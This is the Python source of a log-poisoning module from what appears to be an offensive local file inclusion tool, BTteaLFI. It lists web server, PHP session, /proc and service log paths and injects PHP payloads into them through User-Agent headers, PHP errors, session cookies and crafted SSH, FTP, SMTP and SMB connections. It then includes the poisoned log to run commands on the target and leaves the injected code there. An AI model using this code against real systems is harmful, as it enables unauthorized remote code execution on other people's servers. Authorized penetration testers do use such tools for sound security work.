# BTteaLFI
# Copyright (C) 2024-2027 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import socket
from datetime import datetime, timedelta
from lib.os_shell.base import BaseRceHandler
from lib.logger import random_string, ask_question


FILE_INCLUSION_TYPES = (
    'absolute path',
    'relative path',
    'null byte truncation',
)

LOG_PATHS = {
    'apache': {
        'linux': [
            '/var/log/apache2/access.log',
            '/var/log/apache2/error.log',
            '/var/log/apache/access.log',
            '/var/log/apache/error.log',
            '/var/log/httpd/access_log',
            '/var/log/httpd/error_log',
            '/usr/local/apache2/logs/access_log',
            '/usr/local/apache2/logs/error_log',
            '/usr/local/apache/logs/access_log',
            '/usr/local/apache/logs/error_log',
            '/opt/lampp/logs/access_log',
            '/opt/lampp/logs/error_log',
            '/opt/bitnami/apache/logs/access_log',
            '/opt/bitnami/apache/logs/error_log',
            '/var/log/apache2/other_vhosts_access.log',
        ],
        'windows': [
            'C:/xampp/apache/logs/access.log',
            'C:/xampp/apache/logs/error.log',
            'C:/wamp/logs/access.log',
            'C:/wamp/logs/error.log',
            'C:/wamp64/logs/access.log',
            'C:/wamp64/logs/error.log',
            'C:/Apache24/logs/access.log',
            'C:/Apache24/logs/error.log',
        ],
    },
    'nginx': {
        'linux': [
            '/var/log/nginx/access.log',
            '/var/log/nginx/error.log',
            '/usr/local/nginx/logs/access.log',
            '/usr/local/nginx/logs/error.log',
            '/opt/nginx/logs/access.log',
            '/opt/nginx/logs/error.log',
        ],
        'windows': [
            'C:/nginx/logs/access.log',
            'C:/nginx/logs/error.log',
        ],
    },
    'iis': {
        'windows': [
            'C:/inetpub/logs/LogFiles/W3SVC1/u_ex{DATE}.log',
            'C:/inetpub/logs/LogFiles/W3SVC2/u_ex{DATE}.log',
            'C:/Windows/System32/LogFiles/W3SVC1/u_ex{DATE}.log',
            'C:/Windows/System32/LogFiles/W3SVC2/u_ex{DATE}.log',
        ],
    },
    'litespeed': {
        'linux': [
            '/usr/local/lsws/logs/access.log',
            '/usr/local/lsws/logs/error.log',
            '/var/log/litespeed/access.log',
            '/var/log/litespeed/error.log',
        ],
    },
    'lighttpd': {
        'linux': [
            '/var/log/lighttpd/access.log',
            '/var/log/lighttpd/error.log',
        ],
    },
    'php_error': {
        'linux': [
            '/var/log/php_errors.log',
            '/var/log/php-fpm/error.log',
            '/var/log/php7.0-fpm.log',
            '/var/log/php7.4-fpm.log',
            '/var/log/php8.0-fpm.log',
            '/var/log/php8.1-fpm.log',
            '/var/log/php8.2-fpm.log',
            '/var/log/php8.3-fpm.log',
            '/tmp/php_errors.log',
        ],
        'windows': [
            'C:/xampp/php/logs/php_error_log',
            'C:/wamp/logs/php_error.log',
            'C:/wamp64/logs/php_error.log',
            'C:/Windows/Temp/php_errors.log',
        ],
    },
    'php_session': {
        'linux': [
            '/var/lib/php/sessions/sess_{SESSID}',
            '/var/lib/php5/sessions/sess_{SESSID}',
            '/tmp/sess_{SESSID}',
        ],
        'windows': [
            'C:/xampp/tmp/sess_{SESSID}',
            'C:/wamp/tmp/sess_{SESSID}',
            'C:/wamp64/tmp/sess_{SESSID}',
            'C:/Windows/Temp/sess_{SESSID}',
        ],
    },
    'proc': {
        'linux': [
            '/proc/self/environ',
            '/proc/self/fd/{FD}',
        ],
    },
    'ssh': {
        'linux': [
            '/var/log/auth.log',
            '/var/log/secure',
            '/var/log/sshd.log',
        ],
    },
    'ftp': {
        'linux': [
            '/var/log/vsftpd.log',
            '/var/log/proftpd/proftpd.log',
            '/var/log/pure-ftpd/pure-ftpd.log',
            '/var/log/xferlog',
        ],
        'windows': [
            'C:/inetpub/logs/LogFiles/FTPSVC1/u_ex{DATE}.log',
        ],
    },
    'mail': {
        'linux': [
            '/var/log/mail.log',
            '/var/log/maillog',
            '/var/spool/mail/www-data',
        ],
    },
    'smb': {
        'linux': [
            '/var/log/samba/log.smbd',
            '/var/log/samba/log.nmbd',
        ],
    },
}

WEB_SERVICES = ('apache', 'nginx', 'iis', 'litespeed', 'lighttpd')
PHASE2_SERVICES = ('php_error', 'php_session')
PHASE3_SERVICES = ('proc',)
PHASE4_SERVICES = ('ssh', 'ftp', 'mail', 'smb')

SERVICE_PORT_MAP = {
    'ssh': ('ssh_port', 22),
    'ftp': ('ftp_port', 21),
    'mail': ('smtp_port', 25),
    'smb': ('smb_port', 445),
}


def _detect_web_server(app_banner):
    """Detect web server from fingerprint app_banner string."""
    if not app_banner or app_banner == 'Unknown':
        return ''
    lower = app_banner.lower()
    for server in WEB_SERVICES:
        if server in lower:
            return server
    return ''


def _get_iis_date_paths(path_template, server_date_header=''):
    """Expand IIS log path template with yesterday/today/tomorrow dates."""
    if server_date_header:
        try:
            from email.utils import parsedate_to_datetime
            base = parsedate_to_datetime(server_date_header)
        except Exception:
            base = datetime.now()
    else:
        base = datetime.now()

    paths = []
    for delta in (-1, 0, 1):
        d = base + timedelta(days=delta)
        date_str = d.strftime('%y%m%d')
        paths.append(path_template.replace('{DATE}', date_str))
    return paths


def _test_port(host, port, timeout=3):
    """Test if a TCP port is reachable."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        s.close()
        return True
    except (socket.timeout, ConnectionRefusedError, OSError):
        return False


def _poison_ssh(host, port, php_payload):
    """Inject PHP code into SSH auth log via failed login attempt."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((host, port))
        banner = s.recv(1024)
        s.sendall(f'SSH-2.0-OpenSSH_8.0\r\n'.encode())
        s.recv(4096)
        s.close()
    except Exception:
        pass
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((host, port))
        banner = s.recv(1024)
        s.sendall(f'{php_payload}\n'.encode())
        try:
            s.recv(4096)
        except Exception:
            pass
        s.close()
        return True
    except Exception:
        return False


def _poison_ftp(host, port, php_payload):
    """Inject PHP code into FTP log via failed login attempt."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((host, port))
        s.recv(1024)
        s.sendall(f'USER {php_payload}\r\n'.encode())
        s.recv(1024)
        s.sendall(b'PASS test\r\n')
        s.recv(1024)
        s.sendall(b'QUIT\r\n')
        try:
            s.recv(1024)
        except Exception:
            pass
        s.close()
        return True
    except Exception:
        return False


def _poison_smtp(host, port, php_payload):
    """Inject PHP code into mail log via SMTP envelope."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((host, port))
        s.recv(1024)
        s.sendall(b'HELO localhost\r\n')
        s.recv(1024)
        s.sendall(f'MAIL FROM:<{php_payload}>\r\n'.encode())
        s.recv(1024)
        s.sendall(b'RSET\r\n')
        s.recv(1024)
        s.sendall(b'QUIT\r\n')
        try:
            s.recv(1024)
        except Exception:
            pass
        s.close()
        return True
    except Exception:
        return False


def _poison_smb(host, port, php_payload):
    """Inject PHP code into Samba log via failed login attempt."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((host, port))
        s.sendall(php_payload.encode()[:128])
        try:
            s.recv(1024)
        except Exception:
            pass
        s.close()
        return True
    except Exception:
        return False


class LogPoisonHandler(BaseRceHandler):

    def __init__(self, config, http_client, finding, parts, inject_idx):
        super().__init__(config, http_client, finding, parts, inject_idx)
        self._poisoned_path = ''
        self._poison_service = ''
        self._baseline_body = None

    def setup(self):
        cfg = self.config
        logger = self.logger

        for func_name in self._get_available_exec_funcs():
            self._exec_func = func_name

            if cfg.log_path and cfg.poison_service:
                if self._try_custom_path(cfg.poison_service, cfg.log_path):
                    return True
                return False

            if cfg.poison_service and cfg.poison_service != 'all':
                if self._try_service(cfg.poison_service):
                    return True
                return False

            if self._auto_flow():
                return True

            break

        return False

    def _get_effective_os(self):
        """Get effective OS type from scan result or config."""
        cfg = self.config
        detected = getattr(cfg, '_detected_os', '')
        if detected:
            return detected
        if cfg.os_type != 'all':
            return cfg.os_type
        return ''

    def _calibrate_baseline(self):
        """Calculate base body size by sending two fake paths of different lengths."""
        os_type = self._get_effective_os()
        nonce = random_string(8)

        if os_type == 'windows':
            short = f'C:/{nonce}'
            long_ = f'C:/{nonce}/{nonce}/{nonce}'
        else:
            short = f'/{nonce}'
            long_ = f'/{nonce}/{nonce}/{nonce}'

        short_lfi = self._lfi_path(short)
        long_lfi = self._lfi_path(long_)

        saved = self.logger.verbosity
        self.logger.verbosity = 0
        resp_s = self._send_lfi(short_lfi, silent=True)
        resp_l = self._send_lfi(long_lfi, silent=True)
        self.logger.verbosity = saved

        if (resp_s and resp_s != 'Q' and resp_s != ''
                and resp_l and resp_l != 'Q' and resp_l != ''):
            len_diff = len(resp_l.body) - len(resp_s.body)
            path_diff = len(long_lfi) - len(short_lfi)
            if path_diff > 0 and len_diff > 0:
                echo_factor = round(len_diff / path_diff)
                if echo_factor >= 1 and abs(
                        len_diff - echo_factor * path_diff) <= 2:
                    self._echo_factor = echo_factor
                    self._baseline_body = (
                        len(resp_s.body) - echo_factor * len(short_lfi))
                else:
                    self._baseline_body = -1
            else:
                self._baseline_body = -1
        else:
            self._baseline_body = -1

    def _auto_flow(self):
        """Automatic log poisoning: detect backend, try phases in order."""
        cfg = self.config
        logger = self.logger
        os_type = self._get_effective_os()

        detected_server = _detect_web_server(
            getattr(cfg, '_fingerprint_banner', ''))

        if detected_server:
            logger.info(
                f"detected web server: {detected_server}, "
                f"trying {detected_server} logs first...")
            if self._try_service(detected_server):
                return True
            logger.warning(
                f"{detected_server} log poisoning failed")
            r = ask_question(
                "try all web server log paths? [Y/n] ",
                ['Y', 'N'], 'Y',
                batch=cfg.batch, answers=cfg.answers)
            if r == 'N':
                logger.info("skipping remaining log poisoning attempts")
                return False
            for svc in WEB_SERVICES:
                if svc == detected_server:
                    continue
                if self._try_service(svc):
                    return True
        else:
            logger.info("web server not detected, "
                        "trying all web server log paths...")
            for svc in WEB_SERVICES:
                if self._try_service(svc):
                    return True

        logger.info("trying PHP error log / session poisoning...")
        for svc in PHASE2_SERVICES:
            if self._try_service(svc):
                return True

        if not os_type or os_type == 'linux':
            logger.info(
                "trying /proc/self/environ and /proc/self/fd...")
            if self._try_service('proc'):
                return True

        logger.info(
            "trying system service log poisoning "
            "(SSH, FTP, Mail, Samba)...")
        for svc in PHASE4_SERVICES:
            if self._try_service(svc):
                return True

        return False

    def _try_service(self, service):
        """Try all known log paths for a service."""
        cfg = self.config
        logger = self.logger
        os_type = self._get_effective_os()
        target_host = cfg.target.parsed_url.domain

        if service in SERVICE_PORT_MAP:
            port_attr, default_port = SERVICE_PORT_MAP[service]
            port = getattr(cfg, port_attr, default_port)
            if not _test_port(target_host, port):
                logger.warning(
                    f"{service.upper()} port {port} not reachable on "
                    f"{target_host}, skipping {service} log poisoning")
                return False

        paths_map = LOG_PATHS.get(service, {})
        if not paths_map:
            return False

        os_keys = []
        if os_type == 'linux':
            os_keys = ['linux']
        elif os_type == 'windows':
            os_keys = ['windows']
        else:
            os_keys = ['linux', 'windows']

        for os_key in os_keys:
            paths = paths_map.get(os_key, [])
            for path in paths:
                if '{DATE}' in path:
                    expanded = _get_iis_date_paths(
                        path, self._get_server_date())
                    for p in expanded:
                        if self._try_single_path(service, p):
                            return True
                elif '{SESSID}' in path:
                    sessid = self._get_or_create_session()
                    if sessid:
                        p = path.replace('{SESSID}', sessid)
                        if self._try_single_path(service, p):
                            return True
                elif '{FD}' in path:
                    fd_min, fd_max = cfg.fd_range
                    for fd in range(fd_min, fd_max + 1):
                        p = path.replace('{FD}', str(fd))
                        if self._try_single_path(service, p):
                            return True
                else:
                    if self._try_single_path(service, path):
                        return True
        return False

    def _try_custom_path(self, service, path):
        """Try a user-specified custom log path."""
        self.logger.info(
            f"trying custom log path: {path} "
            f"(service: {service})")
        return self._try_single_path(service, path)

    def _try_single_path(self, service, path):
        """Poison a log file, then try to include it for RCE."""
        logger = self.logger

        lfi_path = self._lfi_path(path)
        resp = self._send_lfi(lfi_path, silent=True)
        if resp == 'Q':
            return False
        if not resp or resp == '':
            return False

        if self._baseline_body is None:
            self._calibrate_baseline()

        if self._baseline_body >= 0:
            factor = getattr(self, '_echo_factor', 0)
            real_content = len(resp.body) - factor * len(lfi_path)
            if real_content <= self._baseline_body:
                return False

        logger.debug(f"file readable: {lfi_path}")

        php_payload = self._eval_stub()
        if not self._inject_php_via_service(service, php_payload):
            return False

        test_marker = random_string()
        result = self._send_eval_lfi(
            lfi_path, f'echo {test_marker}', silent=True)
        if result == 'Q':
            return False
        if result and test_marker in result:
            self._poisoned_path = path
            self._poison_service = service
            logger.info(
                f"log poisoning successful via {lfi_path} "
                f"(service: {service}, func: {self._exec_func})",
                bold=True)
            return True
        return False

    def _inject_php_via_service(self, service, php_payload):
        """Inject PHP payload via the service. Returns True on success."""
        cfg = self.config
        target_host = cfg.target.parsed_url.domain

        if service in WEB_SERVICES or service == 'proc':
            return self._poison_via_http(php_payload)
        elif service == 'php_error':
            return self._poison_via_php_error(php_payload)
        elif service == 'php_session':
            return self._poison_via_session(php_payload)
        elif service == 'ssh':
            port = getattr(cfg, 'ssh_port', 22)
            return _poison_ssh(target_host, port, php_payload)
        elif service == 'ftp':
            port = getattr(cfg, 'ftp_port', 21)
            return _poison_ftp(target_host, port, php_payload)
        elif service == 'mail':
            port = getattr(cfg, 'smtp_port', 25)
            return _poison_smtp(target_host, port, php_payload)
        elif service == 'smb':
            port = getattr(cfg, 'smb_port', 445)
            return _poison_smb(target_host, port, php_payload)
        return False

    def _poison_via_http(self, php_payload):
        """Send HTTP request with PHP code in User-Agent header."""
        target = self.config.target.parsed_url
        resp = self.client.send_request(
            extra_headers={'User-Agent': php_payload},
            silent=True)
        return resp is not None and resp != 'Q' and resp != ''

    def _poison_via_php_error(self, php_payload):
        """Trigger PHP error with PHP code embedded in the request."""
        self._send_lfi(
            self._lfi_path(
                f'/nonexistent_{random_string()}{php_payload}'),
            silent=True)
        return True

    def _poison_via_session(self, php_payload):
        """Inject PHP code into session file via cookie manipulation."""
        sessid = self._get_or_create_session()
        resp = self.client.send_request(
            extra_headers={
                'Cookie': f'PHPSESSID={sessid}',
                'X-Payload': php_payload,
            },
            silent=True)
        return resp is not None and resp != 'Q' and resp != ''

    def _get_or_create_session(self):
        """Get a PHP session ID by sending a request and reading Set-Cookie."""
        resp = self.client.send_request(silent=True)
        if resp and resp != 'Q' and resp != '' and hasattr(resp, 'head'):
            import re
            m = re.search(r'PHPSESSID=([a-zA-Z0-9]+)', resp.head)
            if m:
                return m.group(1)
        sessid = random_string(26)
        return sessid

    def _get_server_date(self):
        """Get Date header from server response."""
        resp = self.client.send_request(silent=True)
        if resp and resp != 'Q' and resp != '' and hasattr(resp, 'head'):
            import re
            m = re.search(r'Date:\s*(.+)', resp.head)
            if m:
                return m.group(1).strip()
        return ''

    def execute(self, cmd):
        """Execute command via log poisoning (re-poison + include)."""
        php_payload = self._eval_stub()
        self._inject_php_via_service(self._poison_service, php_payload)

        lfi_path = self._lfi_path(self._poisoned_path)
        return self._send_eval_lfi(lfi_path, cmd)

    def cleanup(self):
        """No file cleanup needed, but warn about poisoned log."""
        self.logger.warning(
            f"log file '{self._poisoned_path}' has been poisoned - "
            f"PHP code remains in the target's log file")
